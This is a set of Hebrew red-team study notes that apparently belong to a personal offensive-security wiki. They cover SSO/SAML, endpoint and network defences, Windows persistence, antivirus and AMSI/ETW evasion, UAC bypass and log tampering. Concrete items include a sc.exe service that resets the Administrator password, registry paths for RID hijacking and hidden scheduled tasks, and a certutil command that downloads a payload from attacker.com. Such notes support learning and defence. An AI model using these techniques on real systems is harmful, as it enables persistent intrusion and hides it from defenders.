# Additions

SSO:

מנגנון כניסה חד פעמית לכל מערכת - SINGLE SIGN ON זה מנגנון שמאפשר למשתמש להזדהות בכניסה לרשת, ואז יוכל לגשת בחופשיות לכל המשאבים, ללא צורך באימות חוזר.

התהליך מתבסס על פרוטוקולי אימות כמו KERBEROS, SAML או OAUTH בסביבות קלאוד.

זה תמיד כולל התאמתות ראשונית, קבלת טוקן ושליחה אוטומטית של אותו הטוקן לכל השירותים הרלוונטיים ברשת.

SAML:

פרוטוקול מבוסס XML שמאפשר אימות ואישור הרשאות מול שרת שמספק זהויות IDP. בנוסף ישנו ספק שירותים SP שמאפשר למשתמשים לגשת לאפליקציות. כשמשתמש מנסה להתאמת הוא מנותב בין SP לבין IDP. ה-SAML יוצר טיקט למשתמש, כאשר מאמת אותו - הוא מאפשר גישה לשירותים.

בעצם עם אותו הטוקן ניתן להתחבר לכל השירותים דרך ה-SP, במהלך שימוש ב-SSO.

עקיפת הגנות ברשת:

הגנות על גבי ה-HOST:

- AV
- Microsoft Defender
- Host firewall
- logging (sysmon)
- HIDS/HIPS

Signature or anomaly based, secures activities on the endpoint. Detection or Prevention.

- EDR

End Point Solutions Detection and Threat Response.

הגנות על גבי הרשת:

- FireWall

First checkpoint for all traffic that arrives to and from the network.

- SIEM

Detection of suspicious events by SOC teams.

- IDS/IPS

Detection or Prevention of network anomalies.

LOCAL PERSISTENCE:

ניצול משתמשים חלשים "שלא נראים לעין כחשודים":

- הגבהת הרשאות של משתמשים רגילים דרך הוספתם לקבוצות חזקות, כמו אדמינים, או winrm.
- עריכת RID של משתמש חלש על ידי עריכת הרג'סטרי SID. כמובן עם הרשאות SYSTEM.
  HKLM\SAM\SAM\Domains\Account\Users\

קבצי באקדור:

בדסקטופ או בכללי במחשבין ברשת מאוד שימושיים הקבצים שנראים כאלה שמשתמשים בהם, לכן בושה שלא נסות ולנצל את זה.

- החדרת PAYLOAD לקובץ EXE שימושי.
- יצירת SHIRTCUT שימושי שמפנה לקובץ הרצה, אך נראה כמו משהו לגיטימי.

![](../../assets/9f472e014d74.png)

- עריכת FILE ASSOCIATIONS על ידי עריכת הגדרות קבצים ברג'סטרי.

![](../../assets/d7d3a62c512e.png)

יצירת שירותים ברקע

- כלי SC.EXE מאפשר לעצור שירותים בעמדת קצה, מה שנתון לניצול באמצעות החדרת באקדורים.

sc.exe create SUSservice binPath= "net user Administrator Passwd123" start= auto

- עריכת שירותים קיימים

הכי חשוב: ה-PAYLOAD צריך לרוץ בצורה עצמאית, עם הרשאות גבוהות ולהיות חסין. הכי נוח להגדיר שירותים לרוץ על STARTUP.

הרצת SCHEDULE TASKS

- באמצעות SCHTASKS ניתן ליצור משימות מתוזמנות שירוצו על המחשב או בכלל הרשת.
- ניתן להגדיר משימה להיות INVISIBLE על ידי מחיקת SD שכולל בו ACL לאילו יוזרים מורשים לגשת למשימה, אם הוא לא קיים - אף יוזר לא יכול.

HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree\

קובץ STARTUP

- לכל משתמש יש קובץ STARTUP שמריץ תוכניות שנמצאות בו עם כל הדלקת מחשב מחדש.

קובץ RUNONCE

- הכרחת משתמש להריץ תוכנית דרך הרג'סטרי בהתחברות, ברגע שהמחשב נכבה ונדלק מחדש, הערך ייעלם

HKCU\Software\Microsoft\Windows\CurrentVersion\RunOnce

קובץ LOGON

- אותו רעיון

#### 🧪 Introduction to Antivirus

**מה זה:**

אנטי-וירוס (AV) הוא תוכנה שנועדה לזהות, לחסום ולהסיר קוד זדוני ממערכות מחשב.

**איך זה עובד:**

- Signature-based detection: זיהוי קוד על פי חתימות ידועות של נוזקות.
- Heuristic analysis: ניתוח התנהגותי שמנסה לנחש אם קוד חדש הוא זדוני.
- Sandboxing: הרצה של הקוד בסביבה וירטואלית כדי לבדוק את ההתנהגות.
- Cloud-based detection: שליחת דגימות לשרתי ענן של החברה לניתוח בזמן אמת.

**למה זה חשוב לך:**

כדי לבצע התחמקות, עליך להבין איך אנטי-וירוס חושב ומה בדיוק הוא מזהה.

---

#### 🧬 AV Evasion: Shellcode

**מה זה:**

Shellcode הוא קוד בינארי קטן שנועד להרצה במערכת מרגע שהושגה גישת קוד כלשהי. אנטי-וירוס לרוב מזהה shellcode ידוע.

**שיטות התחמקות:**

- Encoding: קידוד של ה-shellcode בצורה שונה (Base64, XOR וכו').
- Packing: דחיסת ה-shellcode וצירוף דחיסה שמריץ אותו בזמן אמת.
- Binders: חיבור בין קובץ תמים לבין shellcode כך שהמשתמש לא יחשוד.
- Crypters: הצפנת shellcode והוספת decryptor שמריץ אותו.

**למה זה עובד:**

AV מסתמך על חתימות או התנהגות חשודה — אם תשנה את המראה או ההתנהגות של ה-shellcode, יש סיכוי שלא יזהו אותו.

---

#### 🌀 Obfuscation Principles

**מה זה:**

עירפול (obfuscation) הוא תהליך של שינוי קוד כך שהוא עדיין עושה את אותה פעולה, אך בצורה קשה להבנה.

**שיטות:**

- שינוי שמות משתנים ופונקציות לשמות רנדומליים.
- הכנסת קוד מיותר או חישובים מסובכים.
- שימוש בהפניות דינמיות במקום שמות קבועים.
- קידוד מחרוזות קריטיות (כמו פקודות PowerShell).

**יתרונות:**

- קשה לחתום או לנתח את הקוד.
- מקשה על מהנדסים הופכיים (Reverse Engineers).

---

#### 🧾 Signature Evasion

**מה זה:**

התחמקות מהזיהוי של אנטי-וירוס שמתבסס על חתימות קוד.

**איך עושים:**

- שינוי מבני של הקוד מבלי לשנות את הפעולה.
- הוספת NOPs או פקודות לא רלוונטיות.
- שימוש בקומפילציה דינמית (Just-In-Time).
- "פיצול" קוד לרכיבים קטנים שמתחברים בריצה.

**למה זה עובד:**

החתימה כבר לא מתאימה לקוד שלך, גם אם הוא עושה את אותה פעולה.

---

#### 🛑 Bypassing UAC

**מה זה:**

User Account Control (UAC) מונע מהרצת קוד בהרשאות אדמין מבלי אישור מהמשתמש.

**שיטות נפוצות:**

- AutoElevate Binaries: קבצי מערכת ש"מרימים" עצמם אוטומטית.
- COM Hijacking: חטיפת רכיבי COM שמופעלים עם הרשאות גבוהות.
- DLL Injection לסרוויסים עם הרשאות.

**למה זה חשוב:**

גישה של SYSTEM או אדמין מאפשרת לך Persistence, Credential Dumping, והרצה חופשית.

---

#### 🧪 Runtime Detection Evasion

**מה זה:**

התחמקות מזיהוי שמתבצע בזמן הריצה (ולא על הקובץ עצמו).

**טכניקות:**

- Bypass AMSI: הסרת או השבתת ה-Antimalware Scan Interface.
- Unhooking: שחזור API-ים של Windows שנחטפו על ידי ה-AV.
- Reflective DLL injection: טעינת קוד לזיכרון מבלי לגשת לדיסק.

**למה זה עובד:**

AV מודרניים מריצים את הקוד ומנתחים אותו בזמן אמת. התחמקות פה קריטית לפעולה שקטה.

---

#### 🕵️‍♀️ Evading Logging and Monitoring

**מה זה:**

מערכות כמו ETW (Event Tracing for Windows) ו-Sysmon עוקבות אחר פעילות חשודה.

**איך לעקוף:**

- Patch ETW/AMSI בזיכרון כך שלא ירשמו אירועים.
- שימוש בקבצי DLL שמנטרלים לוגינג.
- Sysmon tampering או מחיקה של לוגים עם wevtutil.

**למה זה חשוב:**

ללא לוגים — לאנליסט אין קצה חוט להתחיל לחקור אותך.

---

#### 🛠️ Living Off the Land (LOLBAS)

**מה זה:**

שימוש בכלים חוקיים שמותקנים כבר ב-Windows (כמו powershell.exe, reg.exe, mshta.exe, certutil.exe) כדי לבצע פעולות זדוניות.

**למה זה חזק:**

- לא דורש הכנסת קבצים זדוניים.
- קשה יותר לנתח ולזהות.
- כלים חתומים ע"י מיקרוסופט, אז AV לא תמיד חוסם אותם.

**דוגמה:**

bash

CopyEdit

certutil.exe -urlcache -f http://attacker.com/payload.exe payload.exe

(מוריד קובץ באינטרנט בלי wget או [curl](../tools/curl.md))
